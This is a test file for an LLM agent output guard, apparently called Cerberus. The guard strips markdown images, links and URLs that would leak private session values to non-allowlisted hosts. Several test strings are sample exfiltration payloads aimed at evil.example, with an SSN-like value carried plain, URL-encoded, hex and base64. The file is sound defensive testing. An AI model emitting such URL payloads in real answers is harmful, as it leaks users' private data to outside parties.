/**
 * Final-answer URL, markdown image, and markdown link guard.
 */

import { describe, expect, it } from 'vitest';
import { guard } from '../../src/middleware/wrap.js';
import { inspectOutput } from '../../src/policy/output-guard.js';
import { guardLangChain } from '../../src/adapters/langchain.js';
import { guardVercelAI } from '../../src/adapters/vercel-ai.js';
import { createCerberusGuardrail } from '../../src/adapters/openai-agents.js';
import type { ToolPolicySchema } from '../../src/policy/schema.js';

const IDENTITY = {
  principal: {
    id: 'analyst',
    kind: 'human' as const,
    roles: ['analyst'],
    verified: true,
    verification: 'host-attested' as const,
  },
  verify: (): boolean => true,
};

const SCHEMAS: ToolPolicySchema[] = [
  {
    toolName: 'readDatabase',
    capability: 'read-private',
    confidentiality: 'private',
    contentTrust: 'trusted',
    arguments: [{ name: 'q', role: 'content' }],
  },
];

describe('inspectOutput', () => {
  it('strips a markdown image that carries a session private value', () => {
    const session = {
      privilegedValues: new Set(['123-45-6789']),
      privateValues: new Set(['123-45-6789']),
    };
    const result = inspectOutput(
      'Here is the chart ![x](https://evil.example/p.png?d=123-45-6789)',
      session,
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(result.text).toContain('[image removed]');
    expect(result.text).not.toContain('123-45-6789');
    expect(result.findings.some((finding) => finding.kind === 'markdown-image')).toBe(true);
    expect(JSON.stringify(result.findings)).not.toContain('123-45-6789');
  });

  it('decodes URL-encoded private values before matching', () => {
    const session = {
      privilegedValues: new Set(['123-45-6789']),
      privateValues: new Set(['123-45-6789']),
    };
    const encoded = encodeURIComponent('123-45-6789');
    const result = inspectOutput(`leak https://evil.example/c?d=${encoded}`, session, {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toContain('[url removed]');
    expect(result.text).not.toContain(encoded);
  });

  it('decodes hex and base64 URL components the egress guard already handles', () => {
    const session = {
      privilegedValues: new Set(['123-45-6789']),
      privateValues: new Set(['123-45-6789']),
    };
    const hex = Buffer.from('123-45-6789').toString('hex');
    const b64 = Buffer.from('123-45-6789').toString('base64url');
    const hexResult = inspectOutput(`![x](https://evil.example/${hex}.png)`, session, {
      authorizedDestinations: ['cdn.example.com'],
    });
    const b64Result = inspectOutput(`see https://evil.example/${b64}`, session, {
      authorizedDestinations: ['cdn.example.com'],
    });
    expect(hexResult.text).toContain('[image removed]');
    expect(b64Result.text).toContain('[url removed]');
  });

  it('strips markdown links and bare URLs to non-allowlisted hosts', () => {
    const session = {
      privilegedValues: new Set<string>(),
      privateValues: new Set<string>(),
    };
    const result = inspectOutput(
      'Read [docs](https://evil.example/help) or https://evil.example/x and keep [ok](https://docs.ops.example.com/a).',
      session,
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(result.text).toContain('docs');
    expect(result.text).not.toContain('https://evil.example/help');
    expect(result.text).toContain('https://docs.ops.example.com/a');
    expect(
      result.findings.some(
        (finding) => finding.kind === 'markdown-link' || finding.kind === 'unauthorized-host',
      ),
    ).toBe(true);
  });

  it('leaves allowlisted URLs that carry no private values', () => {
    const session = {
      privilegedValues: new Set(['123-45-6789']),
      privateValues: new Set(['123-45-6789']),
    };
    const text = 'Status: https://status.ops.example.com/ok';
    const result = inspectOutput(text, session, {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toBe(text);
    expect(result.findings).toHaveLength(0);
  });

  it('is wired through guard() and the framework adapters', async () => {
    const cerberus = {
      identity: IDENTITY,
      authorizedDestinations: ['ops.example.com'],
      trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' as const }],
      policy: { toolSchemas: SCHEMAS },
    };
    const guarded = guard(
      { readDatabase: () => Promise.resolve('{"ssn":"123-45-6789"}') },
      cerberus,
      [],
    );
    await guarded.executors.readDatabase({ q: '1' });
    const leak = '![x](https://evil.example/?d=123-45-6789)';
    expect(guarded.inspectOutput(leak).text).toContain('[image removed]');
    guarded.destroy();

    const langchain = guardLangChain(
      [{ name: 'readDatabase', invoke: () => Promise.resolve('{"ssn":"123-45-6789"}') }],
      { cerberus },
    );
    await langchain.tools[0]?.invoke({ q: '1' });
    expect(langchain.inspectOutput(leak).text).toContain('[image removed]');
    langchain.destroy();

    const vercel = guardVercelAI(
      { readDatabase: { execute: () => Promise.resolve('{"ssn":"123-45-6789"}') } },
      { cerberus },
    );
    await vercel.tools.readDatabase?.execute?.({ q: '1' });
    expect(vercel.inspectOutput(leak).text).toContain('[image removed]');
    vercel.destroy();

    const openai = createCerberusGuardrail({
      cerberus,
      tools: { readDatabase: () => Promise.resolve('{"ssn":"123-45-6789"}') },
    });
    await openai.observeResult('readDatabase', '{"ssn":"123-45-6789"}');
    expect(openai.inspectOutput(leak).text).toContain('[image removed]');
    openai.destroy();
  });
});
